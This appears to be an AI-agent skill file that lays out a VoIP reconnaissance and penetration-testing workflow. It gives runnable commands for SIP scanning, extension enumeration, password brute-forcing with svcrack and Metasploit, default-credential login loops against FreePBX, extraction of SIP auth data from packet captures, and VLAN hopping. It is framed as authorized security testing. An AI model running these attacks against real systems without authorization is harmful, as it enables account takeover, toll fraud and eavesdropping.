---
name: voip-service-recon
description: >
  SIP enumeration (svmap, sipvicious), VoIP infrastructure mapping, RTP traffic
  detection, Asterisk/FreePBX discovery, SIP trunk enumeration, voicemail system
  identification. Use when discovering VoIP infrastructure or SIP services.
---

# VoIP Service Reconnaissance

## Purpose

Discover and enumerate Voice over IP (VoIP) infrastructure including SIP servers,
PBX systems, VoIP gateways, and related services. VoIP systems are frequently
misconfigured, use default credentials, and expose sensitive organizational
information through extension enumeration, voicemail access, and call detail
records. Compromised VoIP infrastructure can enable eavesdropping, toll fraud,
vishing, and lateral network movement.

## Prerequisites

- **Tools**: sipvicious (svmap, svwar, svcrack), nmap, Wireshark, Metasploit,
  VoIPHopper, sipp, sngrep, sipgrep, enumIAX
- **Environment**: Python 3.8+, Metasploit Framework, network access to target
- **Protocols**: SIP (5060/5061), RTP (10000-20000), IAX2 (4569), H.323 (1720),
  MGCP (2427), SCCP/Skinny (2000)
- **Scope**: Written authorization covering VoIP infrastructure testing

## Core Workflow

### Phase 1 - VoIP Service Discovery

Identify VoIP services through port scanning and service fingerprinting.

```bash
# Scan for common VoIP ports
nmap -sV -sU -p 5060,5061,2000,2427,4569,1720,5038,8088,8089 \
  -iL targets.txt -oA voip-scan

# SIP service discovery with UDP
nmap -sU -p 5060 --script sip-methods,sip-enum-users \
  ${TARGET_NETWORK}/24 -oN sip-udp-scan.txt

# SIP service discovery with TCP
nmap -sV -p 5060,5061 --script sip-methods \
  ${TARGET_NETWORK}/24 -oN sip-tcp-scan.txt

# svmap: SIP scanner from sipvicious suite
svmap ${TARGET_NETWORK}/24 -p 5060

# svmap with specific SIP method
svmap ${TARGET_NETWORK}/24 -p 5060 -m OPTIONS
svmap ${TARGET_NETWORK}/24 -p 5060 -m INVITE
svmap ${TARGET_NETWORK}/24 -p 5060 -m REGISTER

# Scan for Asterisk Manager Interface (AMI)
nmap -sV -p 5038 ${TARGET_NETWORK}/24 -oN ami-scan.txt

# Scan for FreePBX/Asterisk web interfaces
nmap -sV -p 80,443,8080,8088,8089 --script http-title \
  ${TARGET_NETWORK}/24 -oN voip-web-scan.txt

# Discover IAX2 (Inter-Asterisk eXchange) services
nmap -sU -p 4569 ${TARGET_NETWORK}/24 -oN iax2-scan.txt

# Discover SCCP/Skinny (Cisco) phones
nmap -sV -p 2000 ${TARGET_NETWORK}/24 -oN skinny-scan.txt

# Discover MGCP services
nmap -sU -p 2427 ${TARGET_NETWORK}/24 -oN mgcp-scan.txt
```

### Phase 2 - SIP Server Fingerprinting

Identify SIP server software, version, and supported methods.

```bash
# SIP OPTIONS request for server fingerprinting
python3 << 'PYEOF'
import socket

target = "${SIP_SERVER}"
port = 5060

options_req = (
    f"OPTIONS sip:{target} SIP/2.0\r\n"
    f"Via: SIP/2.0/UDP 10.0.0.1:5060;branch=z9hG4bK-test\r\n"
    f"From: <sip:scanner@10.0.0.1>;tag=test123\r\n"
    f"To: <sip:{target}>\r\n"
    f"Call-ID: test-fingerprint@10.0.0.1\r\n"
    f"CSeq: 1 OPTIONS\r\n"
    f"Max-Forwards: 70\r\n"
    f"Content-Length: 0\r\n\r\n"
)

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock.settimeout(5)
sock.sendto(options_req.encode(), (target, port))
try:
    response = sock.recv(4096).decode()
    print(response)
except socket.timeout:
    print("No response (timeout)")
sock.close()
PYEOF

# Nmap SIP enumeration scripts
nmap -sV -p 5060 --script=sip-methods ${SIP_SERVER}

# Extract server header from SIP response
svmap ${SIP_SERVER} -p 5060 | grep -i "User-Agent\|Server"

# Check SIP TLS configuration
openssl s_client -connect ${SIP_SERVER}:5061 2>/dev/null | head -20

# Identify PBX type from web interface
curl -sk "https://${SIP_SERVER}" -o /dev/null -D - | grep -i "server\|x-powered"
curl -sk "https://${SIP_SERVER}/admin/" -o /dev/null -w "%{http_code}"
curl -sk "https://${SIP_SERVER}/freepbx/" -o /dev/null -w "%{http_code}"

# Check for common VoIP web interfaces
for path in /admin /freepbx /asterisk /3cx /mitel /avaya; do
  code=$(curl -sk -o /dev/null -w "%{http_code}" "https://${SIP_SERVER}${path}")
  echo "${path}: ${code}"
done
```

### Phase 3 - SIP Extension Enumeration

Enumerate valid SIP extensions and usernames.

```bash
# svwar: SIP extension/username enumerator
svwar -e 100-999 ${SIP_SERVER} -m REGISTER

# svwar with specific extension range
svwar -e 1000-9999 ${SIP_SERVER} -m REGISTER -p 5060

# svwar using INVITE method (may bypass some restrictions)
svwar -e 100-500 ${SIP_SERVER} -m INVITE

# svwar using OPTIONS method
svwar -e 100-500 ${SIP_SERVER} -m OPTIONS

# svwar using SUBSCRIBE method
svwar -e 100-200 ${SIP_SERVER} -m SUBSCRIBE

# Nmap SIP user enumeration
nmap -sV -p 5060 --script sip-enum-users \
  --script-args sip-enum-users.minext=100,sip-enum-users.maxext=999 \
  ${SIP_SERVER}

# Metasploit SIP enumeration
msfconsole -q -x "
use auxiliary/scanner/sip/enumerator;
set RHOSTS ${SIP_SERVER};
set MINEXT 100;
set MAXEXT 999;
set PADLEN 3;
run;
exit
"

# Custom REGISTER-based enumeration: send SIP REGISTER for each extension
# 401/407 response = extension exists (requires auth)
# 200 response = extension exists with NO authentication required
# No response / 404 = extension does not exist
```

### Phase 4 - SIP Authentication Brute-Force

Test discovered extensions for weak or default credentials.

```bash
# svcrack: SIP password cracker
svcrack -u ${EXTENSION} -d /usr/share/wordlists/rockyou.txt ${SIP_SERVER}

# svcrack with specific extension range
svcrack -u ${EXTENSION} -r 1000-9999 ${SIP_SERVER}

# svcrack with common default passwords
cat << 'EOF' > voip-passwords.txt
1234
12345
123456
password
admin
default
test
0000
1111
9999
EOF
svcrack -u ${EXTENSION} -d voip-passwords.txt ${SIP_SERVER}

# Metasploit SIP credential brute-force
msfconsole -q -x "
use auxiliary/voip/sip_login;
set RHOSTS ${SIP_SERVER};
set USERNAME ${EXTENSION};
set PASS_FILE /usr/share/wordlists/common-passwords.txt;
run;
exit
"

# Test for extensions where password equals extension number
for ext in $(cat discovered-extensions.txt); do
  svcrack -u ${ext} -d <(echo ${ext}) ${SIP_SERVER} 2>/dev/null && \
    echo "[+] Extension ${ext} has password = extension number"
done
```

### Phase 5 - VoIP Network Traffic Analysis

Capture and analyze VoIP signaling and media traffic.

```bash
# Capture SIP traffic with tcpdump
tcpdump -i eth0 -w voip-capture.pcap "port 5060 or port 5061 or portrange 10000-20000"

# Capture SIP signaling only
tcpdump -i eth0 -w sip-signaling.pcap "port 5060 or port 5061"

# Capture RTP media streams
tcpdump -i eth0 -w rtp-media.pcap "portrange 10000-20000"

# Analyze SIP traffic with tshark
tshark -r voip-capture.pcap -Y sip -T fields \
  -e sip.Method -e sip.r-uri -e sip.from.addr -e sip.to.addr

# Extract SIP authentication credentials from captures
tshark -r voip-capture.pcap -Y "sip.auth" -T fields \
  -e sip.auth.username -e sip.auth.realm -e sip.auth.nonce -e sip.auth.response

# Use sngrep for real-time SIP flow visualization
sngrep -I voip-capture.pcap

# Extract RTP streams for audio reconstruction
tshark -r voip-capture.pcap -Y rtp -T fields \
  -e rtp.ssrc -e rtp.p_type -e rtp.seq | sort -u -k1

# Wireshark: Telephony > VoIP Calls for call flow analysis
# Wireshark: Telephony > RTP > RTP Streams for media analysis

# Check for unencrypted RTP (SRTP vs RTP)
tshark -r voip-capture.pcap -Y "rtp && !srtp" | head -10
echo "Unencrypted RTP streams found (potential eavesdropping risk)"

# Detect DTMF tones in RTP (dialed digits)
tshark -r voip-capture.pcap -Y "dtmf || rtp.p_type==101" -T fields \
  -e rtp.ssrc -e dtmf.event
```

### Phase 6 - PBX and Management Interface Enumeration

Enumerate PBX administration interfaces and management APIs.

```bash
# Asterisk Manager Interface (AMI) connection test
# Connect to TCP 5038, grab banner, attempt default login (admin/admin)
# Send: Action: Login\r\nUsername: admin\r\nSecret: admin\r\n\r\n
nmap -sV -p 5038 --script banner ${SIP_SERVER}

# FreePBX web interface enumeration
curl -sk "https://${SIP_SERVER}/admin/config.php" -o /dev/null -w "%{http_code}"
curl -sk "https://${SIP_SERVER}/admin/ajax.php?module=framework&command=getInfo" 2>/dev/null | jq .

# Asterisk REST Interface (ARI)
curl -sk "https://${SIP_SERVER}:8089/ari/api-docs/resources.json" | jq .
curl -sk -u "admin:admin" "https://${SIP_SERVER}:8089/ari/asterisk/info" | jq .

# 3CX management interface
curl -sk "https://${SIP_SERVER}:5001/" -o /dev/null -w "%{http_code}"

# Check for exposed UCP (User Control Panel)
curl -sk "https://${SIP_SERVER}/ucp/" -o /dev/null -w "%{http_code}"

# Test for default credentials on common VoIP platforms
declare -A voip_defaults=(
  ["admin"]="admin password freepbx amp111 passw0rd"
  ["asterisk"]="asterisk"
  ["manager"]="manager"
)

for user in "${!voip_defaults[@]}"; do
  for pass in ${voip_defaults[$user]}; do
    code=$(curl -sk -o /dev/null -w "%{http_code}" -d "username=${user}&password=${pass}" \
      "https://${SIP_SERVER}/admin/config.php")
    if [ "$code" = "302" ] || [ "$code" = "200" ]; then
      echo "[+] Valid credentials: ${user}:${pass}"
    fi
  done
done
```

### Phase 7 - VLAN Hopping and VoIP Network Segmentation Testing

Test network segmentation between voice and data VLANs.

```bash
# Discover VLAN IDs via CDP/LLDP sniffing
tcpdump -i eth0 -nn -v "ether[20:2] == 0x2000" -c 5  # CDP
tcpdump -i eth0 -nn -v "ether proto 0x88cc" -c 5       # LLDP

# VoIPHopper: automated VLAN hopping into voice VLAN
voiphopper -i eth0 -c 0   # CDP sniffing mode
voiphopper -i eth0 -c 1   # CDP spoofing mode

# Manual VLAN configuration after discovering voice VLAN ID
ip link add link eth0 name eth0.${VOICE_VLAN_ID} type vlan id ${VOICE_VLAN_ID}
ip link set eth0.${VOICE_VLAN_ID} up
dhclient eth0.${VOICE_VLAN_ID}

# Scan voice VLAN for SIP services and phone web interfaces
nmap -sV -p 80,443,5060,5061 ${VOICE_SUBNET}/24 -oN voice-vlan-scan.txt
```

## Quick Reference

| Protocol | Port(s)       | Transport | Tool                    |
|----------|---------------|-----------|-------------------------|
| SIP      | 5060          | UDP/TCP   | svmap, svwar, nmap      |
| SIP TLS  | 5061          | TCP/TLS   | openssl, nmap           |
| RTP      | 10000-20000   | UDP       | Wireshark, tshark       |
| IAX2     | 4569          | UDP       | enumIAX, nmap           |
| SCCP     | 2000          | TCP       | nmap                    |
| MGCP     | 2427          | UDP       | nmap                    |
| H.323    | 1720          | TCP       | nmap                    |
| AMI      | 5038          | TCP       | custom scripts          |
| ARI      | 8088/8089     | HTTP/S    | curl                    |

| PBX Platform  | Identifier                          | Default Web Port |
|---------------|-------------------------------------|------------------|
| Asterisk      | `Asterisk PBX` in SIP header        | 8088/8089        |
| FreePBX       | `/admin` web interface              | 80/443           |
| 3CX           | `3CX Phone System` in headers       | 5000/5001        |
| Cisco CUCM    | `Cisco-CUCM` SIP User-Agent         | 443              |
| Avaya         | `Avaya` in SIP Server header        | 443              |
| Mitel          | `MiVoice` in SIP headers           | 443              |

## Constraints

- Never intercept or record actual voice calls without explicit authorization
- Do not perform denial-of-service attacks against VoIP infrastructure
- Limit brute-force attempts to avoid locking out legitimate user extensions
- Coordinate testing with the client to avoid disrupting business communications
- VLAN hopping tests may impact network infrastructure; confirm authorization
- Report unauthorized open registration or default credentials immediately
- Do not make external calls through compromised VoIP systems (toll fraud risk)
- Handle captured SIP credentials with the same sensitivity as any other credentials
- Document all discovered extensions and infrastructure for the client's inventory
